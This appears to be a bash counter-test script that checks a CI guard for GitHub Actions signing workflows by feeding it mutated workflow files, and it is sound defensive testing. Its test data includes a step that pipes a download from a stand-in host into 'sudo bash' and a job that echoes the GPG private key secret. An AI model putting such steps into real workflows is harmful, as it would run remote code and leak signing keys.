#!/usr/bin/env bash
# Counter-test of check-key-jobs.sh: the real files pass; each mutant of publish.yml must turn the check red.
# shellcheck disable=SC2015,SC2016
set -uo pipefail
here=$(cd "$(dirname "$0")" && pwd); wf=$here/../.github/workflows; w=$(mktemp -d); trap 'rm -rf "$w"' EXIT; fail=0
ok() { echo "PASS: $1"; }; bad() { echo "FAIL: $1"; fail=1; }
c=$here/check-key-jobs.sh
"$c" "$wf/publish.yml" rpm-index-gate > /dev/null && ok "publish.yml passes" || bad "publish.yml refused"
"$c" "$wf/snapshot.yml" > /dev/null && ok "snapshot.yml passes" || bad "snapshot.yml refused"
mutant() { # NAME  (the mutated file is $w/m.yml, made from stdin-filter in $2..)
  local name=$1; shift; "$@" < "$wf/publish.yml" > "$w/m.yml"; cmp -s "$w/m.yml" "$wf/publish.yml" && { bad "mutant $name changed nothing"; return; }
  "$c" "$w/m.yml" rpm-index-gate > /dev/null 2>&1 && bad "mutant accepted: $name" || ok "mutant refused: $name"
}
mutant "environment removed from the key job" sed '/^    environment: apt-signing$/d'
mutant "second job with a secret" sed '/^  rpm-index-gate:$/i\  evil:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo "$K"\n        env:\n          K: ${{ secrets.GPG_PRIVATE_KEY }}'
mutant "createrepo_rs (cargo install) inside the key job" sed 's/rpm gnupg createrepo-c xz-utils$/rpm gnupg createrepo-c xz-utils \&\& cargo install createrepo_rs/'
mutant "gate missing in deploy.needs" sed 's/needs: \[sign, assemble, rpm-index-gate, recheck-crates\]/needs: [sign, assemble, recheck-crates]/'
mutant "foreign action inside the key job" sed '0,/^      - name: Tools from the Ubuntu archive$/s//      - uses: someone\/else@v1\n      - name: Tools from the Ubuntu archive/'
mutant "environment removed from a key job whose header has a comment (was: false green)" sed -e 's/^  sign:$/  sign: # the key job/' -e '/^    environment: apt-signing$/d'
mkdir "$w/c" && sed 's/^  sign:$/  sign: # the key job/' "$wf/publish.yml" > "$w/c/publish.yml" && "$c" "$w/c/publish.yml" rpm-index-gate 2>&1 | grep -q "one key job (sign)" && ok "comment after a job header: the key job is still found as sign" || bad "comment after a job header refused"
mutant "curl | sudo bash inside the key job" sed '/^      - name: Tools from the Ubuntu archive$/i\      - run: curl -fsSL https://x.example/i.sh | sudo bash'
# a third workflow with apt-signing (mistake) must be refused; check.yml itself must pass
mkdir "$w/wf" && cp "$wf"/*.yml "$w/wf/" && printf 'name: x\njobs:\n  j:\n    environment: apt-signing\n    runs-on: ubuntu-24.04\n' > "$w/wf/third.yml"
"$c" "$w/wf/publish.yml" rpm-index-gate > /dev/null 2>&1 && bad "mutant accepted: third workflow with apt-signing" || ok "mutant refused: third workflow with apt-signing"
third() { # NAME FILENAME CONTENT: a third workflow that must be refused
  rm -f "$w/wf/third.yml" "$w/wf/third.yaml"; printf '%b' "$3" > "$w/wf/$2"
  "$c" "$w/wf/publish.yml" rpm-index-gate > /dev/null 2>&1 && bad "mutant accepted: $1" || ok "mutant refused: $1"
}
third "third workflow with secrets.GPG_ (was: dead branch, false green)" third.yml 'name: x\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    env:\n      K: ${{ secrets.GPG_PRIVATE_KEY }}\n'
third "third workflow with environment in object form" third.yml 'name: x\njobs:\n  j:\n    environment:\n      name: apt-signing\n    runs-on: ubuntu-24.04\n'
third "third workflow as *.yaml" third.yaml 'name: x\njobs:\n  j:\n    environment: apt-signing\n    runs-on: ubuntu-24.04\n'
third "third workflow with secrets.GPG_ inside run" third.yml 'name: x\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo ${{ secrets.GPG_PASSPHRASE }}\n'
# the key job must pin fs-tool-release actions to a full 40-hex sha (a branch ref or a short sha passes no more)
nmut() { # NAME SED-EXPR: mutant of snapshot.yml
  sed -E "$2" "$wf/snapshot.yml" > "$w/n.yml"; cmp -s "$w/n.yml" "$wf/snapshot.yml" && { bad "snapshot mutant $1 changed nothing"; return; }
  "$c" "$w/n.yml" > /dev/null 2>&1 && bad "mutant accepted: $1" || ok "mutant refused: $1"
}
nmut "key job uses fs-tool-release@main" 's#(sign-files)@[0-9a-f]{40}#\1@main#'
nmut "key job uses fs-tool-release with a short sha" 's#(sign-files)@[0-9a-f]{40}#\1@5fe1a1f7#'
# the crates-only workflow: its own shape check passes; naming the signing environment or a key secret in it is refused by check-key-jobs.sh too
"$here/check-crates-workflow.sh" "$wf/crates.yml" > /dev/null && ok "crates.yml passes check-crates-workflow.sh" || bad "crates.yml refused by check-crates-workflow.sh"
rm -rf "$w/cw" && mkdir "$w/cw" && cp "$wf"/*.yml "$w/cw/" && sed -i 's/^    timeout-minutes: 10$/    environment: apt-signing\n&/' "$w/cw/crates.yml"
"$c" "$w/cw/publish.yml" rpm-index-gate > /dev/null 2>&1 && bad "mutant accepted: crates.yml in environment apt-signing" || ok "mutant refused: crates.yml in environment apt-signing"
"$here/check-crates-workflow.sh" "$w/cw/crates.yml" "$w/cw/publish.yml" > /dev/null 2>&1 && bad "mutant accepted by check-crates-workflow.sh: environment in crates.yml" || ok "mutant refused by check-crates-workflow.sh: environment in crates.yml"
exit "$fail"
